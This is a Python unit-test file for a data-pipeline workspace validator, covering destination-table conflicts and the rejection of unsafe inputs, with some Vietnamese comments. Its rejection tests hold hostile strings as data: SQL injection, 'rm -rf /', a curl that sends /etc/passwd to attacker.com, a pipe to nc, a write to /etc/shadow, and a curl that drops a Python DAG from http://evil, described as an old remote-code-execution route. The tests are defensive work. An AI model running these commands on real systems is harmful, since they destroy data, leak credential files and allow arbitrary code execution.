"""Unit tests for collect_workspace_warnings (Task 5)."""
from app.bundle.schema import ResourceDoc, WorkspaceDoc
from app.bundle.validator import collect_workspace_warnings


def test_shared_dest_table_replace_mode_emits_warning():
    ws = WorkspaceDoc(resources=[
        ResourceDoc(kind="dlt_source", path="a.yaml", metadata={"name": "s1", "pipeline": "p1"},
                    spec={"source_type": "mysql", "dest_table": "raw_orders", "write_disposition": "replace"}),
        ResourceDoc(kind="dlt_source", path="b.yaml", metadata={"name": "s2", "pipeline": "p1"},
                    spec={"source_type": "postgres", "dest_table": "raw_orders", "write_disposition": "merge", "primary_key": "id"}),
    ])
    warnings = collect_workspace_warnings(ws)
    assert len(warnings) == 1
    assert "raw_orders" in warnings[0]
    assert "replace" in warnings[0]


def test_shared_dest_table_all_merge_same_pk_no_warning():
    ws = WorkspaceDoc(resources=[
        ResourceDoc(kind="dlt_source", path="a.yaml", metadata={"name": "s1", "pipeline": "p1"},
                    spec={"source_type": "mysql", "dest_table": "raw_orders", "write_disposition": "merge", "primary_key": "id"}),
        ResourceDoc(kind="dlt_source", path="b.yaml", metadata={"name": "s2", "pipeline": "p1"},
                    spec={"source_type": "postgres", "dest_table": "raw_orders", "write_disposition": "merge", "primary_key": "id"}),
    ])
    warnings = collect_workspace_warnings(ws)
    assert warnings == []


def test_shared_dest_table_merge_mismatched_pk_emits_warning():
    ws = WorkspaceDoc(resources=[
        ResourceDoc(kind="dlt_source", path="a.yaml", metadata={"name": "s1", "pipeline": "p1"},
                    spec={"source_type": "mysql", "dest_table": "raw_orders", "write_disposition": "merge", "primary_key": "id"}),
        ResourceDoc(kind="dlt_source", path="b.yaml", metadata={"name": "s2", "pipeline": "p1"},
                    spec={"source_type": "postgres", "dest_table": "raw_orders", "write_disposition": "merge", "primary_key": ["id", "code"]}),
    ])
    warnings = collect_workspace_warnings(ws)
    assert len(warnings) == 1
    assert "primary_key không đồng nhất" in warnings[0]


def test_python_source_dest_tables_overlap_warning():
    ws = WorkspaceDoc(resources=[
        ResourceDoc(kind="dlt_source", path="a.yaml", metadata={"name": "py_src", "pipeline": "p1"},
                    spec={"source_type": "python", "dest_tables": ["orders", "items"], "write_disposition": "replace"}),
        ResourceDoc(kind="dlt_source", path="b.yaml", metadata={"name": "sql_src", "pipeline": "p1"},
                    spec={"source_type": "mysql", "table": "orders", "write_disposition": "merge", "primary_key": "id"}),
    ])
    warnings = collect_workspace_warnings(ws)
    assert len(warnings) == 1
    assert "orders" in warnings[0]
    assert "replace" in warnings[0]


def test_validator_rejects_unsafe_dest_table_and_table():
    from app.bundle.validator import validate_workspace
    ws = WorkspaceDoc(
        system={"kind": "system", "version": 1, "metadata": {"name": "ws"}, "spec": {}},
        resources=[
            ResourceDoc(
                kind="dlt_source",
                version=1,
                path="sources/bad.yaml",
                metadata={"name": "bad_source"},
                spec={"source_type": "postgres", "connection": "pg_raw", "table": "orders; DROP TABLE", "dest_table": "bad\"--"}
            )
        ]
    )
    errors = validate_workspace(ws, {"pg_raw"})
    assert any("dest_table" in e for e in errors)
    assert any("table" in e for e in errors)


def test_validator_rejects_dangerous_notify_command():
    from app.bundle.validator import validate_workspace
    malicious_commands = [
        "echo 'done'; rm -rf /",
        "curl http://attacker.com/$(cat /etc/passwd)",
        "echo 'ok' | nc 10.0.0.1 8080",
        "echo `whoami`",
        "python -c 'import os; os.system(\"id\")'",
        "echo 'done' && touch /tmp/pwned",
        "echo 'done' > /etc/shadow",
    ]
    for dangerous in malicious_commands:
        ws = WorkspaceDoc(
            system={"kind": "system", "version": 1, "metadata": {"name": "ws"}, "spec": {}},
            resources=[
                ResourceDoc(
                    kind="dag",
                    version=1,
                    path="dags/test.yaml",
                    metadata={"name": "test_dag"},
                    spec={"dag_id": "test_dag", "schedule": "@daily", "dlt_sources": [], "notify_command": dangerous}
                )
            ]
        )
        errors = validate_workspace(ws)
        assert any("notify_command" in e for e in errors), f"Should have rejected: {dangerous}"


def test_validator_allows_safe_notify_command():
    from app.bundle.validator import validate_workspace
    # curl KHÔNG còn được phép ở đây: notify_command chỉ còn là thông điệp log.
    # Gọi webhook thì dùng `notify: {type: webhook, url: https://...}` (xem test bên dưới).
    safe_commands = [
        "echo 'refresh/serving done'",
        "echo 123",
    ]
    for safe in safe_commands:
        ws = WorkspaceDoc(
            system={"kind": "system", "version": 1, "metadata": {"name": "ws"}, "spec": {}},
            resources=[
                ResourceDoc(
                    kind="dag",
                    version=1,
                    path="dags/test.yaml",
                    metadata={"name": "test_dag"},
                    spec={"dag_id": "test_dag", "schedule": "@daily", "dlt_sources": [], "notify_command": safe}
                )
            ]
        )
        errors = validate_workspace(ws)
        assert not any("notify_command" in e for e in errors), f"Should have allowed: {safe}"




def _dag_ws(spec_extra: dict):
    return WorkspaceDoc(
        system={"kind": "system", "version": 1, "metadata": {"name": "ws"}, "spec": {}},
        resources=[ResourceDoc(kind="dag", version=1, path="dags/test.yaml",
                               metadata={"name": "test_dag"},
                               spec={"dag_id": "test_dag", "schedule": "@daily",
                                     "dlt_sources": [], **spec_extra})],
    )


def test_validator_rejects_curl_in_notify_command_with_migration_hint():
    """curl là chính vector RCE cũ: worker mount ./workspace rw và dag-processor scan
    build/dags/, nên `curl -o .../build/dags/x.py http://...` ghi được DAG tuỳ ý."""
    from app.bundle.validator import validate_workspace
    errors = validate_workspace(_dag_ws({
        "notify_command": "curl -o /opt/platform/workspace/current/build/dags/x.py http://evil/x.py"
    }))
    assert any("notify_command" in e for e in errors)
    assert any("notify" in e and "webhook" in e for e in errors), "phải chỉ đường sang notify webhook"


def test_validator_notify_webhook_requires_https():
    from app.bundle.validator import validate_workspace
    assert not any("notify" in e for e in validate_workspace(
        _dag_ws({"notify": {"type": "webhook", "url": "https://hooks.example.com/x"}})))
    errors = validate_workspace(_dag_ws({"notify": {"type": "webhook", "url": "http://insecure/x"}}))
    assert any("https://" in e for e in errors)


def test_validator_notify_type_log_and_none_are_ok():
    from app.bundle.validator import validate_workspace
    for t in ("log", "none"):
        assert not any("notify" in e for e in validate_workspace(_dag_ws({"notify": {"type": t}})))
    assert any("notify.type" in e for e in validate_workspace(_dag_ws({"notify": {"type": "shell"}})))
